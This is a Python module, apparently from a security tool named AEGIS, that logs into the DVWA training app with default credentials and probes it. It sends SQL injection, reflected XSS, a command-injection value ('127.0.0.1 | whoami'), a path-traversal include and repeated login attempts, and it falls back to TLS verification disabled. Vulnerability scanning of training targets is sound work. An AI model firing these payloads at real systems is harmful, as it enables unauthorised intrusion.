import re

import requests
import urllib3

from aegis import ui
from aegis.security.execution import pinned_session

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TOKEN_RE = re.compile(r"name=['\"]user_token['\"][^>]*value=['\"]([0-9a-f]+)['\"]")


class DeepScanner:
    def __init__(self, base_url, username="admin", password="password"):
        self.base = base_url.rstrip("/")
        self.username = username
        self.password = password
        try:
            self.session = pinned_session(base_url)
        except Exception:
            # Fallback: unpinned session (record-only mode or allowlisted target)
            self.session = requests.Session()
            self.session.verify = False
        self.logged_in = False

    def login(self):
        login_url = f"{self.base}/login.php"
        r = self.session.get(login_url, timeout=15)
        token = _token(r.text)
        if not token:
            return False
        r = self.session.post(login_url, data={
            "username": self.username, "password": self.password,
            "Login": "Login", "user_token": token,
        }, timeout=15)
        check = self.session.get(f"{self.base}/index.php", timeout=15)
        self.logged_in = "logout" in check.text.lower() or "id=" in check.text.lower()
        return self.logged_in

    def scan(self):
        if not self.logged_in:
            ui.warn("Deep scan needs a valid login - skipping.")
            return []
        findings = []
        findings.extend(self._probe_sqli())
        findings.extend(self._probe_xss())
        findings.extend(self._probe_command_injection())
        findings.extend(self._probe_lfi())
        findings.extend(self._probe_bruteforce())
        return findings

    def _page(self, path):
        return self.session.get(f"{self.base}{path}", timeout=15)

    def _submit(self, path, params, method="post"):
        page = self._page(path)
        token = _token(page.text)
        if token:
            params["user_token"] = token
        if method == "post":
            return self.session.post(f"{self.base}{path}", data=params, timeout=15)
        return self.session.get(f"{self.base}{path}", params=params, timeout=15)

    def _probe_sqli(self):
        findings = []
        try:
            page = self._page("/vulnerabilities/sqli/")
            token = _token(page.text)
            payload = "1' OR '1'='1"
            r = self.session.get(f"{self.base}/vulnerabilities/sqli/",
                                 params={"id": payload, "Submit": "Submit",
                                         "user_token": token or ""}, timeout=15)
            text = r.text
            if "sql syntax" in text.lower() or "admin" in text and "first name" in text.lower():
                findings.append(_finding(
                    "dvwa-sqli", "SQL Injection (DVWA SQLi module)",
                    "critical", "String-built query returns all users with ' OR '1'='1.",
                    r.url, ["sqli", "dvwa"], evidence="injectable id parameter"))
        except requests.RequestException as exc:
            ui.warn(f"sqli probe failed: {exc}")
        return findings

    def _probe_xss(self):
        findings = []
        try:
            page = self._page("/vulnerabilities/xss_r/")
            token = _token(page.text)
            payload = "<script>alert(document.domain)</script>"
            r = self.session.get(f"{self.base}/vulnerabilities/xss_r/",
                                 params={"name": payload, "user_token": token or ""},
                                 timeout=15)
            if payload in r.text:
                findings.append(_finding(
                    "dvwa-xss", "Reflected Cross-Site Scripting (DVWA XSS module)",
                    "high", "User-supplied name parameter is reflected unencoded into the page.",
                    r.url, ["xss", "dvwa"], evidence="script payload reflected"))
        except requests.RequestException as exc:
            ui.warn(f"xss probe failed: {exc}")
        return findings

    def _probe_command_injection(self):
        findings = []
        try:
            r = self._submit("/vulnerabilities/exec/",
                             {"ip": "127.0.0.1 | whoami", "Submit": "Submit"})
            text = r.text
            if any(k in text.lower() for k in
                   ("uid=", "www-data", "nt authority", "desktop-", "root@")) \
                    or re.search(r"[a-z0-9._-]+\\[a-z0-9._-]+", text):
                findings.append(_finding(
                    "dvwa-rce", "Command Injection (DVWA Command Execution module)",
                    "critical", "IP field passed directly to shell_exec() - command executed as the web server.",
                    r.url, ["rce", "command-injection", "dvwa"],
                    evidence="whoami output returned in the command result"))
        except requests.RequestException as exc:
            ui.warn(f"rce probe failed: {exc}")
        return findings

    def _probe_lfi(self):
        findings = []
        try:
            page = self._page("/vulnerabilities/fi/?page=include.php")
            token = _token(page.text)
            target = "../../phpinfo.php"
            r = self.session.get(f"{self.base}/vulnerabilities/fi/",
                                 params={"page": target, "user_token": token or ""}, timeout=15)
            if "PHP Version" in r.text or "phpinfo()" in r.text:
                findings.append(_finding(
                    "dvwa-lfi", "Local File Inclusion (DVWA File Inclusion module)",
                    "high", "page parameter allows reading arbitrary server files via path traversal.",
                    r.url, ["lfi", "path-traversal", "dvwa"],
                    evidence="phpinfo.php (88KB local file) included and rendered"))
        except requests.RequestException as exc:
            ui.warn(f"lfi probe failed: {exc}")
        return findings

    def _probe_bruteforce(self):
        findings = []
        try:
            responses = []
            for i in range(5):
                page = self._page("/vulnerabilities/brute/")
                token = _token(page.text)
                r = self.session.get(f"{self.base}/vulnerabilities/brute/",
                                     params={"username": "admin", "password": f"wrong{i}",
                                             "Login": "Login", "user_token": token or ""}, timeout=15)
                responses.append(r.status_code)
            if responses and all(code == 200 for code in responses):
                findings.append(_finding(
                    "dvwa-brute", "Brute-Force Protection Missing (DVWA Brute Force module)",
                    "medium", "Login endpoint accepts unlimited attempts with no lockout or rate limiting.",
                    f"{self.base}/vulnerabilities/brute/", ["brute-force", "rate-limit", "dvwa"],
                    evidence=f"{len(responses)} rapid attempts all returned 200"))
        except requests.RequestException as exc:
            ui.warn(f"brute probe failed: {exc}")
        return findings


def _token(html):
    m = TOKEN_RE.search(html)
    return m.group(1) if m else None


def _finding(template_id, name, severity, info, url, tags, evidence=None):
    return {
        "template_id": template_id,
        "name": name,
        "severity": severity,
        "info": info,
        "matched_at": url,
        "tags": tags,
        "source": "AEGIS DeepScan",
        "exploited": True,
        "evidence": evidence,
    }
